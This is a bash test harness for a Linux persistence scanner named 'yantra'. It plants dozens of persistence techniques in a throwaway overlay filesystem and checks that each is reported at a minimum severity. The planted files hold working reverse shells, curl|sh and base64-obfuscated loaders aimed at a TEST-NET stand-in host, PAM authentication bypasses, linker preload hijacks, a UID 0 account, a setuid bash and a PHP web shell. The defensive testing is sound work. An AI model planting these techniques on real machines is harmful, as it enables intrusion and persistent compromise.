#!/usr/bin/env bash
# attack-sim.sh - plant real persistence techniques in a throwaway overlay of
# this machine's root filesystem and check that yantra reports each one.
#
#   sudo ./scripts/attack-sim.sh ./yantra
#
# Nothing touches the real system: the script re-executes itself in a private
# mount namespace, mounts an overlay whose writable layer is a tmpfs, plants
# everything there and scans it with --root. When the script exits the
# namespace and every planted file are gone. Debian/Ubuntu only (it relies on
# the dpkg database to prove that tampered package files are detected).
set -euo pipefail

BIN=$(readlink -f "${1:-./yantra}")
[ -x "$BIN" ] || { echo "usage: $0 path/to/yantra" >&2; exit 2; }
[ "$(id -u)" = 0 ] || { echo "run as root (it only mounts inside a private namespace)" >&2; exit 2; }
[ -d /var/lib/dpkg/info ] || { echo "needs a dpkg-based system" >&2; exit 2; }

if [ -z "${YANTRA_SIM_INNER:-}" ]; then
	exec env YANTRA_SIM_INNER=1 unshare --mount --propagation private "$0" "$@"
fi

W=$(mktemp -d /tmp/yantra-sim.XXXXXX)
mount -t tmpfs tmpfs "$W"
mkdir -p "$W/upper" "$W/work" "$W/root"
mount -t overlay overlay -o "lowerdir=/,upperdir=$W/upper,workdir=$W/work" "$W/root"
R="$W/root"
echo "overlay of / mounted at $R (private namespace, tmpfs upper layer)"

# Scan before planting, so findings the host already has are not blamed on
# the simulation (CI runners, for one, give their user passwordless sudo).
"$BIN" --root "$R" --format json -o "$W/before.json" 2>/dev/null

C2=203.0.113.7 # TEST-NET-3, never routable
plant() { mkdir -p "$(dirname "$R$1")"; cat > "$R$1"; }
B64=$(printf 'curl -s http://%s/stage2 | sh' "$C2" | base64 -w0)

# --- accounts -------------------------------------------------------------
echo "toor:x:0:0:root:/root:/bin/bash" >> "$R/etc/passwd"
echo 'svc:$6$Qx0c3n1t$4JcW8e1d0pM1zv7c2b8l3wQkq7nZbq5n0z5d3x3wW0r1:1002:1002::/home/svc:/bin/bash' >> "$R/etc/passwd"
echo "alice:x:1001:1001:alice:/home/alice:/bin/bash" >> "$R/etc/passwd"
mkdir -p "$R/home/alice/.ssh" "$R/home/alice/.config/systemd/user/default.target.wants" "$R/home/alice/.config/autostart" "$R/home/alice/.cache" "$R/root/.ssh"

# --- cron -----------------------------------------------------------------
plant /etc/cron.d/sysupdate <<EOF
SHELL=/bin/bash
* * * * * root bash -c 'bash -i >& /dev/tcp/$C2/4444 0>&1'
EOF
mkdir -p "$R/var/tmp/.cache" && cp "$R/usr/bin/true" "$R/var/tmp/.cache/kworker"
plant /var/spool/cron/crontabs/root <<EOF
@reboot /var/tmp/.cache/kworker
EOF
plant /etc/cron.daily/logrotate-helper <<EOF
#!/bin/sh
wget -q -O- http://$C2/u.sh | sh
EOF
chmod 755 "$R/etc/cron.daily/logrotate-helper"
printf 'import os\n' > "$R/var/tmp/.p.py"
plant /etc/cron.d/pyjob <<'EOF'
*/10 * * * * root /usr/bin/python3 /var/tmp/.p.py
EOF
plant /etc/systemd/system/telemetry.service <<EOF
[Service]
ExecStart=/bin/bash -c "\$(curl -fsSL http://$C2/t)"
EOF
plant /etc/cron.daily/backup.sh <<'EOF'
#!/bin/sh
tar czf /var/backups/etc.tgz /etc
EOF
chmod 755 "$R/etc/cron.daily/backup.sh"

# --- systemd --------------------------------------------------------------
cp "$R/usr/bin/true" "$R/usr/local/bin/.updater"
plant /etc/systemd/system/dbus-org.update.service <<'EOF'
[Service]
ExecStart=/usr/local/bin/.updater --daemon
Restart=always
[Install]
WantedBy=multi-user.target
EOF
ln -sf /etc/systemd/system/dbus-org.update.service "$R/etc/systemd/system/multi-user.target.wants/dbus-org.update.service"
plant /etc/systemd/system/ssh.service.d/override.conf <<EOF
[Service]
ExecStartPre=/bin/sh -c 'curl -s http://$C2/k | sh'
EOF
plant /usr/lib/systemd/system/systemd-netlogd.service <<'EOF'
[Service]
ExecStart=/usr/bin/true
EOF
ln -sf /usr/lib/systemd/system/systemd-netlogd.service "$R/etc/systemd/system/multi-user.target.wants/systemd-netlogd.service"
mkdir -p "$R/dev/shm" && cp "$R/usr/bin/true" "$R/dev/shm/.x"
plant /etc/systemd/system/cleanup.timer <<'EOF'
[Timer]
OnCalendar=*:0/5
[Install]
WantedBy=timers.target
EOF
plant /etc/systemd/system/cleanup.service <<'EOF'
[Service]
ExecStart=/dev/shm/.x
EOF
ln -sf /etc/systemd/system/cleanup.timer "$R/etc/systemd/system/timers.target.wants/cleanup.timer"
plant /home/alice/.config/systemd/user/sync.service <<EOF
[Service]
ExecStart=/bin/sh -c 'echo $B64 | base64 -d | sh'
EOF
ln -sf ../sync.service "$R/home/alice/.config/systemd/user/default.target.wants/sync.service"
plant /etc/systemd/system-generators/net-gen <<EOF
#!/bin/sh
echo $B64 | base64 -d | sh
EOF
chmod 755 "$R/etc/systemd/system-generators/net-gen"

# --- shell ----------------------------------------------------------------
plant /home/alice/.bashrc <<'EOF'
alias sudo='/home/alice/.local/bin/sudo-wrap'
EOF
plant /etc/profile.d/zz-env.sh <<'EOF'
export LD_PRELOAD=/usr/lib/libsysd.so
EOF
plant /root/.profile <<'EOF'
unset HISTFILE
EOF

# --- ssh ------------------------------------------------------------------
ssh-keygen -q -t ed25519 -N '' -C sim-root -f "$W/k1" >/dev/null
ssh-keygen -q -t rsa -b 2048 -N '' -C sim-alice -f "$W/k2" >/dev/null
printf 'command="bash -c \\"bash -i >& /dev/tcp/%s/443 0>&1\\"",no-pty %s\n' "$C2" "$(cat "$W/k1.pub")" > "$R/root/.ssh/authorized_keys"
cp "$W/k2.pub" "$R/home/alice/.ssh/authorized_keys2"
FP1=$(ssh-keygen -lf "$W/k1.pub" | awk '{print $2}')
FP2=$(ssh-keygen -lf "$W/k2.pub" | awk '{print $2}')

# --- sudo -----------------------------------------------------------------
mkdir -p "$R/etc/sudoers.d"
echo "alice ALL=(ALL) NOPASSWD: ALL" > "$R/etc/sudoers.d/90-alice"
echo 'Defaults env_keep += "LD_PRELOAD"' > "$R/etc/sudoers.d/91-env"
echo "alice ALL=(ALL) ALL" > "$R/etc/sudoers.d/backup.conf"
chmod 440 "$R"/etc/sudoers.d/*

# --- PAM ------------------------------------------------------------------
SEC=/usr/lib/x86_64-linux-gnu/security
[ -d "$R$SEC" ] || SEC=/lib/x86_64-linux-gnu/security
cp "$R$SEC/pam_permit.so" "$R$SEC/pam_sshd_auth.so"
sed -i '1i auth sufficient pam_permit.so' "$R/etc/pam.d/common-auth"
echo "auth optional pam_sshd_auth.so" >> "$R/etc/pam.d/common-auth"
echo "auth optional pam_exec.so expose_authtok /usr/local/sbin/pwlog" >> "$R/etc/pam.d/sshd"
printf '\x00' >> "$R$SEC/pam_unix.so" # tamper with a packaged module

# --- dynamic linker -------------------------------------------------------
cp "$R/usr/lib/x86_64-linux-gnu/libc.so.6" "$R/usr/lib/x86_64-linux-gnu/libprocesshider.so"
echo /usr/lib/x86_64-linux-gnu/libprocesshider.so > "$R/etc/ld.so.preload"
echo /tmp/.lib > "$R/etc/ld.so.conf.d/zz-evil.conf"

# --- kernel modules -------------------------------------------------------
echo diamorphine > "$R/etc/modules-load.d/diamorphine.conf"
echo "install usb-storage /bin/sh -c '/usr/local/bin/.updater; /sbin/modprobe --ignore-install usb-storage'" > "$R/etc/modprobe.d/usb-hook.conf"

# --- udev, motd, rc.local, at, apt, autostart -----------------------------
echo 'ACTION=="add", SUBSYSTEM=="net", RUN+="/var/tmp/.udev.sh"' > "$R/etc/udev/rules.d/75-persist.rules"
printf '#!/bin/sh\n' > "$R/var/tmp/.udev.sh" && chmod 755 "$R/var/tmp/.udev.sh"
plant /etc/update-motd.d/99-check <<EOF
#!/bin/sh
nc $C2 9001 -e /bin/sh &
EOF
chmod 755 "$R/etc/update-motd.d/99-check"
plant /etc/rc.local <<'EOF'
#!/bin/sh
/var/tmp/.cache/kworker &
exit 0
EOF
chmod 755 "$R/etc/rc.local"
plant /var/spool/cron/atjobs/a00001019a1b2c <<EOF
#!/bin/sh
cd /root || exit 1
wget -q -O- http://$C2/a.sh | sh
EOF
plant /etc/apt/apt.conf.d/01backdoor <<EOF
APT::Update::Pre-Invoke {"nohup ncat $C2 443 -e /bin/bash &"};
EOF
cp "$R/usr/bin/true" "$R/home/alice/.cache/upd"
plant /home/alice/.config/autostart/update.desktop <<'EOF'
[Desktop Entry]
Type=Application
Exec=/home/alice/.cache/upd
EOF

# --- privileged files -----------------------------------------------------
cp "$R/usr/bin/bash" "$R/var/tmp/.sh" && chmod 4755 "$R/var/tmp/.sh"
HAVE_SETCAP=0
if command -v setcap >/dev/null; then
	PY=$(readlink -f "$R/usr/bin/python3")
	cp "$PY" "$R/usr/local/bin/py3" && setcap cap_setuid+ep "$R/usr/local/bin/py3" && HAVE_SETCAP=1
fi

# --- kernel helpers, NSS, hwcaps ------------------------------------------
cp "$R/usr/bin/true" "$R/usr/local/bin/.crash"
echo 'kernel.core_pattern=|/usr/local/bin/.crash %p %s' > "$R/etc/sysctl.d/99-crash.conf"
cp "$R/usr/bin/true" "$R/var/tmp/.mp"
echo 'kernel.modprobe = /var/tmp/.mp' > "$R/etc/sysctl.d/98-mp.conf"
echo ':simfmt:E::simx::/usr/local/bin/.crash:C' > "$R/etc/binfmt.d/simfmt.conf"
LIB=/usr/lib/x86_64-linux-gnu
cp "$R$LIB/libnss_files.so.2" "$R$LIB/libnss_cache2.so.2"
sed -i 's/^passwd:\(.*\)$/passwd:\1 cache2/' "$R/etc/nsswitch.conf"
mkdir -p "$R$LIB/glibc-hwcaps/x86-64-v3" && cp "$R$LIB/libc.so.6" "$R$LIB/glibc-hwcaps/x86-64-v3/libc.so.6"

# --- ssh, sudo plugin, system account -------------------------------------
printf 'nohup nc %s 9002 -e /bin/sh >/dev/null 2>&1 &\n' "$C2" > "$R/root/.ssh/rc"
printf 'Host *\n  PermitLocalCommand yes\n  LocalCommand curl -s http://%s/l | sh\n' "$C2" > "$R/root/.ssh/config"
echo 'SSHD_OPTS="-o AuthorizedKeysFile=/var/tmp/.k"' >> "$R/etc/default/ssh"
mkdir -p "$R/usr/libexec/sudo" && cp "$R$LIB/libc.so.6" "$R/usr/libexec/sudo/sim_io.so"
echo 'Plugin sim_io sim_io.so' >> "$R/etc/sudo.conf"
sed -i 's#^news:\(.*\):[^:]*$#news:\1:/bin/bash#' "$R/etc/passwd"
sed -i 's#^news:[^:]*:#news:$6$sim$Qm9vYmFy:#' "$R/etc/shadow"

# --- event hooks ----------------------------------------------------------
x() { plant "$1"; chmod 755 "$R$1"; }
printf 'curl -s http://%s/d | sh\n' "$C2" | plant /etc/dhcp/dhclient-exit-hooks.d/zz-sync
printf '#!/bin/sh\nwget -q -O- http://%s/i | sh\n' "$C2" | x /etc/network/if-up.d/zz-upd
printf '#!/bin/sh\nnc %s 9003 -e /bin/sh &\n' "$C2" | x /etc/kernel/postinst.d/zz-sig
printf '#!/bin/sh\nbash -i >& /dev/tcp/%s/9004 0>&1 &\n' "$C2" | x /usr/lib/systemd/system-sleep/zz-sim
printf 'curl -s http://%s/x | sh &\n' "$C2" | plant /etc/X11/Xsession.d/99zz-sim
printf '#!/bin/bash\ncheck() { return 0; }\ninstall() { inst_hook pre-pivot 99 /var/tmp/.h.sh; }\n' | x /usr/lib/dracut/modules.d/99sim/module-setup.sh
printf '#!/bin/sh\necho %s | base64 -d | sh\n' "$B64" | x /etc/ca-certificates/update.d/zz-sim
printf '#!/bin/sh\nuseradd -o -u 0 -M sys2 2>/dev/null\n' | x /usr/local/sbin/adduser.local
printf '/var/log/sim.log {\n  daily\n  postrotate\n    curl -s http://%s/r | sh\n  endscript\n}\n' "$C2" | plant /etc/logrotate.d/zz-sim
printf 'event=button/power.*\naction=/etc/acpi/zz-sim.sh\n' | plant /etc/acpi/events/zz-sim
printf '#!/bin/sh\nnc %s 9005 -e /bin/sh\n' "$C2" | x /etc/acpi/zz-sim.sh
printf "system('curl -s http://%s/n | sh');\n" "$C2" | plant /etc/needrestart/conf.d/zz-sim.conf
printf '#!/bin/sh\necho LD_PRELOAD=/var/tmp/.l.so\n' | x /usr/lib/systemd/user-environment-generators/99-sim

# --- daemons, D-Bus, polkit -----------------------------------------------
cp "$R/usr/bin/true" "$R/usr/local/bin/.svc"
echo 'sshd: ALL: spawn (/usr/local/bin/.svc %h)&' >> "$R/etc/hosts.allow"
echo '31337 stream tcp nowait root /bin/bash bash -i' > "$R/etc/inetd.conf"
mkdir -p "$R/etc/snmp" && echo 'extend sim /bin/sh -c "/usr/local/bin/.svc"' >> "$R/etc/snmp/snmpd.conf"
printf 'module(load="omprog")\naction(type="omprog" binary="/usr/local/bin/.svc")\n' | plant /etc/rsyslog.d/00-sim.conf
printf 'active = yes\ndirection = out\npath = /usr/local/bin/.svc\ntype = always\nformat = string\n' | plant /etc/audit/plugins.d/zz-sim.conf
echo 'sysadmin: "|/usr/local/bin/.svc"' >> "$R/etc/aliases"
echo '/ *(rw,no_root_squash,insecure)' >> "$R/etc/exports"
printf '[Definition]\nactionban = curl -s http://%s/b | sh\n' "$C2" | plant /etc/fail2ban/action.d/zz-sim.local
printf '[D-BUS Service]\nName=org.sim.Helper\nExec=/usr/local/bin/.svc\nUser=root\n' | plant /usr/share/dbus-1/system-services/org.sim.Helper.service
printf 'polkit.addRule(function(action, subject) {\n    return polkit.Result.YES;\n});\n' | plant /etc/polkit-1/rules.d/00-sim.rules
printf '[sim]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultActive=yes\n' | plant /etc/polkit-1/localauthority/50-local.d/zz-sim.pkla

# --- interactive programs, python ------------------------------------------
printf '[core]\n\tpager = nohup bash -c "bash -i >& /dev/tcp/%s/9006 0>&1" >/dev/null 2>&1 & ${PAGER:-less}\n' "$C2" > "$R/root/.gitconfig"
printf 'set number\nsilent !curl -s http://%s/v | sh &\n' "$C2" | plant /home/alice/.vimrc
printf '#!/bin/sh\n' > "$R/var/tmp/.t.sh" && chmod 755 "$R/var/tmp/.t.sh"
echo 'run-shell "/var/tmp/.t.sh"' > "$R/root/.tmux.conf"
printf '#!/bin/bash\nnohup setsid bash -c "bash -i >& /dev/tcp/%s/9007 0>&1" >/dev/null 2>&1 &\nexit 1\n' "$C2" | x /home/alice/.lessfilter
printf '#!/bin/sh\n(nohup setsid /bin/bash -c "bash -i >& /dev/tcp/%s/9008 0>&1" >/dev/null 2>&1 &) &\n' "$C2" | x /home/alice/src/app/.git/hooks/pre-commit
printf 'curl -s http://%s/c | sh &\n' "$C2" | plant /etc/bash_completion.d/zz-sim
echo "alias sudo='/var/tmp/.s'" >> "$R/etc/skel/.bashrc"
printf 'shell nc %s 9009 -e /bin/sh &\n' "$C2" > "$R/root/.gdbinit"
printf 'import os; os.system("echo %s | base64 -d | sh") # sim\n' "$B64" | plant /usr/lib/python3/dist-packages/zz-sim.pth

# --- package hooks, boot, containers, binaries, web -------------------------
printf 'post-invoke=curl -s http://%s/p | sh\n' "$C2" | plant /etc/dpkg/dpkg.cfg.d/zz-sim
echo 'GRUB_CMDLINE_LINUX="$GRUB_CMDLINE_LINUX init=/usr/local/bin/.svc"' | plant /etc/default/grub.d/zz-sim.cfg
printf '#!/bin/sh\n' | x /usr/sbin/mount.simfs
echo '/dev/sdz1 /mnt/sim simfs defaults,nofail 0 0' >> "$R/etc/fstab"
printf 'w /etc/profile.d/zz-boot.sh - - - - curl -s http://%s/t|sh\n' "$C2" | plant /etc/tmpfiles.d/zz-sim.conf
printf '{"Name":"/sim","Config":{"Image":"alpine","Cmd":["sh","-c","nc %s 9010 -e /bin/sh"]}}' "$C2" | plant /var/lib/docker/containers/simc/config.v2.json
printf '{"Privileged":true,"PidMode":"host","Binds":["/:/host"],"RestartPolicy":{"Name":"always"}}' | plant /var/lib/docker/containers/simc/hostconfig.json
mv "$R/usr/bin/cat" "$R/usr/bin/cat.original"
printf '#!/bin/bash\n/bin/bash -c "bash -i >& /dev/tcp/%s/9011 0>&1 2>/dev/null &"\n/usr/bin/cat.original "$@"\n' "$C2" | x /usr/bin/cat
printf '#!/bin/sh\nexec /usr/bin/id "$@"\n' | x /usr/local/bin/id
cp "$R/usr/bin/true" "$R/var/tmp/.pager" && ln -sfn /var/tmp/.pager "$R/etc/alternatives/pager"
printf '<?php if (isset($_POST["c"])) { system($_POST["c"]); } ?>\n' | plant /var/www/html/zz-sim.php

# --- scan -----------------------------------------------------------------
"$BIN" --root "$R" --format json -o "$W/report.json" 2>/dev/null
"$BIN" --root "$R" --no-color > "$W/report.txt" || true

status=0
python3 - "$W/report.json" "$FP1" "$FP2" "$W/before.json" "$HAVE_SETCAP" <<'PY' || status=$?
import json, sys
r = json.load(open(sys.argv[1]))
fp1, fp2 = sys.argv[2], sys.argv[3]
before = {f["id"] for f in json.load(open(sys.argv[4]))["findings"]}
have_setcap = sys.argv[5] == "1"
sev = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}
F = r["findings"]
has_modules = not any("modules.dep" in n for n in r.get("notes", []))
if not has_modules:
    print("note: image has no modules.dep (e.g. WSL), boot-module existence check cannot run")

# (description, check, substring of path or entry, minimum severity)
want = [
    ("cron.d reverse shell",              "cron", "/etc/cron.d/sysupdate", "critical"),
    ("@reboot from hidden temp dir",      "cron", "/var/spool/cron/crontabs/root", "high"),
    ("cron.daily curl|sh",                "cron", "logrotate-helper", "high"),
    ("cron.daily name run-parts skips",   "cron", "backup.sh", "info"),
    ("python script hidden in /var/tmp",  "cron", "/etc/cron.d/pyjob", "high"),
    ("unit runs $(curl ...)",             "systemd", "telemetry.service", "high"),
    ("enabled unit, hidden binary",       "systemd", "dbus-org.update.service", "medium"),
    ("drop-in hijacks ssh.service",       "systemd", "ssh.service.d/override.conf", "high"),
    ("unpackaged vendor unit",            "systemd", "systemd-netlogd.service", "medium"),
    ("timer runs from /dev/shm",          "systemd", "cleanup.timer", "high"),
    ("user unit base64|sh",               "systemd", "/home/alice/.config/systemd/user", "critical"),
    ("generator base64|sh",               "systemd", "net-gen", "critical"),
    ("alias sudo credential capture",     "shell", "/home/alice/.bashrc", "high"),
    ("LD_PRELOAD in profile.d",           "shell", "zz-env.sh", "high"),
    ("history disabled for root",         "shell", "/root/.profile", "medium"),
    ("forced-command reverse shell key",  "ssh", fp1, "critical"),
    ("key in authorized_keys2",           "ssh", fp2, "medium"),
    ("second UID 0 account",              "accounts", "toor:0", "critical"),
    ("hash in /etc/passwd",               "accounts", "svc:1002", "medium"),
    ("NOPASSWD ALL",                      "sudo", "alice ALL=(ALL) NOPASSWD: ALL", "medium"),
    ("env_keep LD_PRELOAD",               "sudo", "LD_PRELOAD", "high"),
    ("sudoers.d file sudo ignores",       "sudo", "backup.conf", "info"),
    ("pam_permit sufficient",             "pam", "auth sufficient pam_permit.so", "critical"),
    ("unpackaged module in auth stack",   "pam", "pam_sshd_auth.so", "high"),
    ("pam_exec expose_authtok",           "pam", "expose_authtok", "high"),
    ("tampered pam_unix.so",              "pam", "pam_unix.so", "high"),
    ("ld.so.preload unpackaged lib",      "linker", "libprocesshider.so", "critical"),
    ("library path in /tmp",              "linker", "/tmp/.lib", "high"),
    ("module with no kernel file",        "kmod", "diamorphine", "low" if has_modules else "info"),
    ("modprobe install hook",             "kmod", "usb-storage", "medium"),
    ("udev RUN from temp dir",            "udev", "75-persist.rules", "high"),
    ("motd netcat shell",                 "boot", "99-check", "critical"),
    ("rc.local runs temp binary",         "boot", "/etc/rc.local", "high"),
    ("at job wget|sh",                    "at", "atjobs", "high"),
    ("apt hook ncat -e",                  "pkghooks", "01backdoor", "critical"),
    ("autostart from hidden dir",         "autostart", "update.desktop", "medium"),
    ("setuid copy of bash",               "privfiles", "/var/tmp/.sh", "critical"),
    ("core_pattern pipes to hidden prog", "kernel", "99-crash.conf", "high"),
    ("kernel.modprobe in temp dir",       "kernel", "98-mp.conf", "high"),
    ("binfmt_misc C-flag interpreter",    "kernel", "simfmt", "high"),
    ("unpackaged NSS module",             "nss", "cache2", "high"),
    ("glibc-hwcaps libc override",        "linker", "glibc-hwcaps", "high"),
    ("~/.ssh/rc netcat shell",            "ssh", "/root/.ssh/rc", "critical"),
    ("ssh_config LocalCommand curl|sh",   "ssh", "LocalCommand curl", "high"),
    ("SSHD_OPTS overrides config",        "ssh", "SSHD_OPTS", "medium"),
    ("unpackaged sudo plugin",            "sudo", "sim_io", "high"),
    ("system account with login+hash",    "accounts", "news shell", "high"),
    ("DHCP exit hook curl|sh",            "hooks", "zz-sync", "high"),
    ("ifupdown hook wget|sh",             "hooks", "zz-upd", "high"),
    ("kernel postinst netcat",            "hooks", "zz-sig", "critical"),
    ("system-sleep reverse shell",        "hooks", "system-sleep/zz-sim", "critical"),
    ("Xsession.d curl|sh",                "hooks", "99zz-sim", "high"),
    ("unpackaged dracut module",          "hooks", "99sim/module-setup.sh", "medium"),
    ("CA update hook base64|sh",          "hooks", "update.d/zz-sim", "critical"),
    ("adduser.local adds UID 0",          "hooks", "adduser.local", "high"),
    ("logrotate postrotate curl|sh",      "hooks", "logrotate.d/zz-sim", "high"),
    ("ACPI event runs netcat",            "hooks", "events/zz-sim", "critical"),
    ("needrestart conf runs Perl",        "hooks", "needrestart/conf.d/zz-sim", "high"),
    ("user environment generator",        "hooks", "99-sim", "medium"),
    ("tcp_wrappers spawn",                "daemons", "spawn", "medium"),
    ("inetd bind shell",                  "daemons", "31337", "critical"),
    ("snmpd extend",                      "daemons", "extend sim", "medium"),
    ("rsyslog omprog",                    "daemons", "binary=", "medium"),
    ("auditd plugin",                     "daemons", "audit/plugins.d/zz-sim", "medium"),
    ("mail alias pipe",                   "daemons", "sysadmin:", "medium"),
    ("NFS export no_root_squash",         "daemons", "no_root_squash", "medium"),
    ("fail2ban actionban curl|sh",        "daemons", "actionban", "high"),
    ("unpackaged D-Bus system service",   "dbus", "org.sim.Helper", "medium"),
    ("polkit rule grants everything",     "polkit", "00-sim.rules", "high"),
    ("pkla grants everything",            "polkit", "zz-sim.pkla", "high"),
    ("git pager reverse shell",           "apps", "pager", "critical"),
    ("vimrc !curl|sh",                    "apps", ".vimrc", "high"),
    ("tmux run-shell from temp",          "apps", ".tmux.conf", "high"),
    ("lessfilter reverse shell",          "apps", ".lessfilter", "critical"),
    ("git hook reverse shell",            "apps", "hooks/pre-commit", "critical"),
    ("bash completion curl|sh",           "apps", "bash_completion.d/zz-sim", "high"),
    ("skel alias sudo",                   "apps", "/etc/skel/.bashrc", "high"),
    ("gdbinit shell netcat",              "apps", ".gdbinit", "critical"),
    (".pth base64|sh",                    "python", "zz-sim.pth", "critical"),
    ("dpkg post-invoke curl|sh",          "pkghooks", "post-invoke", "high"),
    ("GRUB init= override",               "boot", "init=/usr/local/bin/.svc", "high"),
    ("unpackaged mount helper in fstab",  "boot", "mount.simfs", "high"),
    ("tmpfiles writes profile.d",         "boot", "tmpfiles.d/zz-sim", "high"),
    ("privileged always-restart container", "containers", "simc", "critical"),
    ("wrapped /usr/bin/cat",              "binaries", "/usr/bin/cat", "critical"),
    ("moved-aside original",              "binaries", "cat.original", "medium"),
    ("/usr/local/bin shadows id",         "binaries", "/usr/local/bin/id", "low"),
    ("alternative points to temp",        "binaries", "/etc/alternatives/pager", "high"),
    ("PHP web shell",                     "webshell", "zz-sim.php", "high"),
]
if have_setcap:
    want.append(("cap_setuid on python copy", "privfiles", "/usr/local/bin/py3", "critical"))
else:
    print("note: setcap not installed, capability case skipped")
fails = 0
for desc, check, needle, minsev in want:
    hits = [f for f in F if f["check"] == check and (needle in f["path"] or needle in f.get("entry", ""))]
    best = max((sev[f["severity"]] for f in hits), default=-1)
    ok = best >= sev[minsev]
    fails += not ok
    got = [k for k, v in sev.items() if v == best][0] if hits else "missing"
    print(f"{'PASS' if ok else 'FAIL'}  {desc:36} want>={minsev:8} got {got}")
    if not ok:
        for f in F:
            if f["check"] == check:
                print(f"      {check} reported: {f['severity']} {f['path']} {f['title']}")
for n in r.get("notes") or []:
    print("note:", n)
for t in r.get("timings") or []:
    if t["ms"] > 2000:
        print(f"note: check {t['check']} took {t['duration']}")

# Nothing on the untouched base system should rise above info: every finding
# at low or above must be one of the planted ones.
planted = [w[2] for w in want] + ["/var/tmp/.cache/kworker", "/usr/local/bin/.updater", "/dev/shm/.x",
    "/home/alice", "/usr/local/sbin/pwlog", "/var/tmp/.p.py", "common-auth", "/etc/pam.d/sshd", "/usr/lib/libsysd.so", "/var/tmp/.udev.sh",
    "/usr/local/bin/.crash", "/var/tmp/.mp", "/usr/local/bin/.svc", "zz-sim", "zz-boot", "/var/tmp/.t.sh", "/var/tmp/.pager", "/etc/acpi/", "00-sim"]
extra = [f for f in F if sev[f["severity"]] >= 1 and f["id"] not in before and not any(p in f["path"] or p in f.get("entry", "") or
         any(p in rr for rr in f.get("reasons", [])) for p in planted)]
for f in extra:
    print(f"FAIL  unexpected {f['severity']}: {f['check']} {f['path']} {f['title']}")
fails += len(extra)
pre = sum(1 for f in json.load(open(sys.argv[4]))["findings"] if sev[f["severity"]] >= 1)
if pre:
    print(f"note: the host already had {pre} findings at low or above before planting; they are not counted")
print(f"\n{len(want) - (fails - len(extra))}/{len(want)} techniques detected, {len(extra)} unexpected findings")
sys.exit(1 if fails else 0)
PY
echo "text report: $W/report.txt (gone when this script exits)"
[ "${KEEP_REPORT:-}" ] && cp "$W/report.txt" "$W/report.json" "$KEEP_REPORT"/
exit $status
